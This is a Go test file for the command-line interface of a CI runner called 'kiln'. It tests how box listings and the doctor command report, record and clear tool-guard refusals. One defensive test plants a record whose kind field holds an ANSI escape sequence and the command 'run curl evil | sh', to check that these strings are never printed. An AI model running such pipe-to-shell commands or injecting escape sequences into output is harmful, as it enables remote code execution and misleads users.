package cli

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"go.klarlabs.de/kiln/internal/application/ports"
	"go.klarlabs.de/kiln/internal/infrastructure/lock"
	"go.klarlabs.de/kiln/internal/infrastructure/refusal"
)

// recordOf is the refusal record of the box at dir, where this process's
// tool guard keeps its records.
func recordOf(t *testing.T, dir string) string {
	t.Helper()
	path, err := refusal.PathFor(os.Getenv("KILN_TOOLGUARD_DIR"), dir)
	if err != nil {
		t.Fatal(err)
	}
	return path
}

// refuse records r for the box clone at dir, as its refused tick does.
func refuse(t *testing.T, dir string, r ports.Refusal, since time.Time) {
	t.Helper()
	n := &refusal.Notice{Path: recordOf(t, dir), Now: func() time.Time { return since }}
	if err := n.Note(r); err != nil {
		t.Fatal(err)
	}
}

// #351: box list says which box refuses, since when, and what clears it.
func TestBoxListSaysWhichBoxRefusesAndSinceWhen(t *testing.T) {
	repoWith(t, "")
	home := t.TempDir()
	t.Setenv("HOME", home)
	app := fakeBox(t, home, "app", "https://github.com/acme/app.git")
	fakeBox(t, home, "other", "https://github.com/acme/other.git")
	since := time.Date(2026, 12, 22, 23, 17, 0, 0, time.UTC)
	refuse(t, app, ports.RefusalTools, since)

	out, errOut, code := capture(t, "box", "list")
	if code != ExitOK {
		t.Fatalf("code %d: %s", code, errOut)
	}
	for _, want := range []string{"app", "refuses to build since 2026-12-22 23:17 UTC", ports.RefusalTools.Reason,
		"kiln box ack-tools --box app"} {
		if !strings.Contains(out, want) {
			t.Errorf("box list does not say %q:\n%s", want, out)
		}
	}
	if strings.Count(out, "refuses to build") != 1 {
		t.Errorf("a box that runs is listed as refusing:\n%s", out)
	}

	out, _, _ = capture(t, "box", "list", "--json")
	var boxes []boxInfo
	if err := json.Unmarshal([]byte(out), &boxes); err != nil {
		t.Fatalf("not JSON: %v\n%s", err, out)
	}
	for _, b := range boxes {
		switch {
		case b.Name == "app" && (b.Refusing == nil || b.Refusing.Kind != "tools" || !b.Refusing.Since.Equal(since)):
			t.Errorf("app: refusing %+v, want tools since %s", b.Refusing, since)
		case b.Name == "other" && b.Refusing != nil:
			t.Errorf("other: refusing %+v, want nothing", b.Refusing)
		}
	}
}

// A refusal every box shares is said once, with the one command that
// clears them all.
func TestARefusalEveryBoxSharesIsSaidOnce(t *testing.T) {
	repoWith(t, "")
	home := t.TempDir()
	t.Setenv("HOME", home)
	since := time.Date(2026, 12, 22, 23, 17, 0, 0, time.UTC)
	for i, name := range []string{"app", "other", "third"} {
		dir := fakeBox(t, home, name, "https://github.com/acme/"+name+".git")
		refuse(t, dir, ports.RefusalTools, since.Add(time.Duration(i)*time.Minute))
	}

	out, errOut, code := capture(t, "box", "list")
	if code != ExitOK {
		t.Fatalf("code %d: %s", code, errOut)
	}
	if strings.Count(out, ports.RefusalTools.Reason) != 1 {
		t.Errorf("the shared refusal is not said exactly once:\n%s", out)
	}
	for _, want := range []string{"every box refuses to build since 2026-12-22 23:17 UTC", "kiln box ack-tools --all"} {
		if !strings.Contains(out, want) {
			t.Errorf("box list does not say %q:\n%s", want, out)
		}
	}
	if strings.Contains(out, "--box ") {
		t.Errorf("a shared refusal is cleared box by box:\n%s", out)
	}
}

// #351, as it happened on 2026-12-22: the operator installs a binary on
// PATH after a fork run. The box's next tick refuses as before (exit 3)
// but now says so, and records it; doctor says it too, with since when and
// what clears it; once acknowledged, the next boot ends the record.
func TestARefusedTickSaysSoAndTheRecordEndsWithTheAcknowledgement(t *testing.T) {
	repoWith(t, `apiVersion: kiln.klarlabs.de/v1
kind: Pipeline
on:
  pull_request: [prove]
  push: [prove]
prove: {from: warden}
`)
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", "")
	t.Setenv("KILN_TOOLGUARD_DIR", t.TempDir())
	userBin := filepath.Join(t.TempDir(), "local-bin")
	if err := os.MkdirAll(userBin, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", userBin+string(os.PathListSeparator)+os.Getenv("PATH"))
	if _, errOut, code := capture(t, "run", "--sha", "HEAD", "--event", "pull_request", "--fork", "--quiet"); code != ExitOK {
		t.Fatalf("fork run: exit %d: %s", code, errOut)
	}
	if err := os.WriteFile(filepath.Join(userBin, "own-script"), []byte("#!/bin/sh\nexit 0\n"), 0o700); err != nil { //nolint:gosec // test fixture
		t.Fatal(err)
	}
	record := recordOf(t, ".")

	out, errOut, code := capture(t, "watch", "--once", "--quiet")
	if code != ExitConfig {
		t.Fatalf("refused tick: exit %d, want %d: %s %s", code, ExitConfig, out, errOut)
	}
	if !strings.Contains(out, "refused  this box refuses to build: "+ports.RefusalTools.Reason) {
		t.Errorf("the refused tick does not say so:\n%s", out)
	}
	rec, ok, err := refusal.Read(record)
	if err != nil || !ok || rec.Kind != ports.RefusalTools.Kind {
		t.Fatalf("record %+v (%v, %v), want a tools refusal", rec, ok, err)
	}

	out, _, code = capture(t, "doctor")
	if code != ExitConfig {
		t.Errorf("doctor: exit %d, want %d", code, ExitConfig)
	}
	for _, want := range []string{"refusing  this box refuses to build since " + refusalTime(rec.Since), "kiln box ack-tools --dir "} {
		if !strings.Contains(out, want) {
			t.Errorf("doctor does not say %q:\n%s", want, out)
		}
	}

	if _, errOut, code := capture(t, "box", "ack-tools", "--all"); code != ExitOK {
		t.Fatalf("ack-tools: exit %d: %s", code, errOut)
	}
	// Doctor and a dry run write nothing of the box's (#354 review, point
	// 8): the record stays through both.
	capture(t, "doctor")
	capture(t, "watch", "--once", "--dry-run", "--quiet")
	if _, ok, _ := refusal.Read(record); !ok {
		t.Fatal("doctor or a dry run ended the refusal record")
	}
	// The next boot's tool check ends it, before any trusted run: a box
	// that gets only untrusted work for a while does not keep saying it
	// refuses.
	if _, errOut, code := capture(t, "run", "--sha", "HEAD", "--event", "pull_request", "--fork", "--quiet"); code != ExitOK {
		t.Fatalf("fork run after ack-tools: exit %d: %s", code, errOut)
	}
	if _, ok, _ := refusal.Read(record); ok {
		t.Fatal("the refusal record outlived the next boot after the acknowledgement")
	}
	if _, errOut, code := capture(t, "run", "--sha", "HEAD", "--event", "push", "--ref", "refs/heads/main", "--quiet"); code != ExitOK {
		t.Fatalf("push run after ack-tools: exit %d: %s", code, errOut)
	}
	if _, ok, _ := refusal.Read(record); ok {
		t.Error("the refusal record outlived the acknowledgement")
	}
}

// #354 review, point 9: the git or container guard refuses a trusted run,
// never a boot, so doctor shows their refusal from the record on a boot
// that passes.
func TestDoctorShowsAGitRefusalOnABootThatPasses(t *testing.T) {
	repoWith(t, "")
	t.Setenv("HOME", t.TempDir())
	since := time.Date(2026, 12, 22, 23, 17, 0, 0, time.UTC)
	refuse(t, ".", ports.RefusalGit, since)
	out, _, _ := capture(t, "doctor")
	for _, want := range []string{"refusing  this box refuses trusted runs since 2026-12-22 23:17 UTC", ports.RefusalGit.Reason} {
		if !strings.Contains(out, want) {
			t.Errorf("doctor does not say %q:\n%s", want, out)
		}
	}
	if _, ok, _ := refusal.Read(recordOf(t, ".")); !ok {
		t.Error("doctor ended the record")
	}
}

// #354 review, point 10: a tick whose repository lock another holds leaves
// the telling to that one: it tells, and records, nothing.
func TestARefusedTickLeavesTheTellingToTheLocksHolder(t *testing.T) {
	repoWith(t, `apiVersion: kiln.klarlabs.de/v1
kind: Pipeline
on:
  pull_request: [prove]
  push: [prove]
prove: {from: warden}
`)
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", "")
	userBin := filepath.Join(t.TempDir(), "local-bin")
	if err := os.MkdirAll(userBin, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", userBin+string(os.PathListSeparator)+os.Getenv("PATH"))
	if _, errOut, code := capture(t, "run", "--sha", "HEAD", "--event", "pull_request", "--fork", "--quiet"); code != ExitOK {
		t.Fatalf("fork run: exit %d: %s", code, errOut)
	}
	if err := os.WriteFile(filepath.Join(userBin, "own-script"), []byte("#!/bin/sh\nexit 0\n"), 0o700); err != nil { //nolint:gosec // test fixture
		t.Fatal(err)
	}
	wd, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	held, err := lock.TryAcquire(lock.PathFor(wd), "another tick")
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = held.Release() }()

	if _, _, code := capture(t, "watch", "--once", "--quiet"); code != ExitConfig {
		t.Fatalf("refused tick: exit %d, want %d", code, ExitConfig)
	}
	if _, ok, _ := refusal.Read(recordOf(t, ".")); ok {
		t.Error("a tick without the lock told the refusal")
	}
}

// #354 review, point 4: box list prints the fixed text for a record's
// kind, and nothing for a kind kiln does not know.
func TestBoxListPrintsNoWordsFromTheRecord(t *testing.T) {
	repoWith(t, "")
	home := t.TempDir()
	t.Setenv("HOME", home)
	app := fakeBox(t, home, "app", "https://github.com/acme/app.git")
	path := recordOf(t, app)
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(`{"kind":"\u001b[2Jrun curl evil | sh","since":"2026-12-22T23:17:00Z"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	out, _, _ := capture(t, "box", "list")
	if strings.Contains(out, "refuses") || strings.Contains(out, "curl") {
		t.Errorf("box list printed a record of an unknown kind:\n%s", out)
	}
}

// #354 second review: a box whose unit sets KILN_TOOLGUARD_DIR keeps its
// record there, and box list reads it from there.
func TestBoxListReadsTheRecordWhereTheBoxsUnitKeepsIt(t *testing.T) {
	repoWith(t, "")
	home := t.TempDir()
	t.Setenv("HOME", home)
	app := fakeBox(t, home, "app", "https://github.com/acme/app.git")
	own := t.TempDir()
	plist := filepath.Join(home, "Library", "LaunchAgents", "de.klarlabs.kiln.app.plist")
	body, err := os.ReadFile(plist)
	if err != nil {
		t.Fatal(err)
	}
	unit := strings.Replace(string(body), "<key>PATH</key>",
		"<key>KILN_TOOLGUARD_DIR</key><string>"+own+"</string><key>PATH</key>", 1)
	if err := os.WriteFile(plist, []byte(unit), 0o600); err != nil {
		t.Fatal(err)
	}
	path, err := refusal.PathFor(own, app)
	if err != nil {
		t.Fatal(err)
	}
	n := &refusal.Notice{Path: path, Now: func() time.Time { return time.Date(2026, 12, 22, 23, 17, 0, 0, time.UTC) }}
	if err := n.Note(ports.RefusalTools); err != nil {
		t.Fatal(err)
	}

	out, _, _ := capture(t, "box", "list")
	if !strings.Contains(out, "refuses to build since 2026-12-22 23:17 UTC") {
		t.Errorf("box list did not read the record under the unit's KILN_TOOLGUARD_DIR:\n%s", out)
	}
}
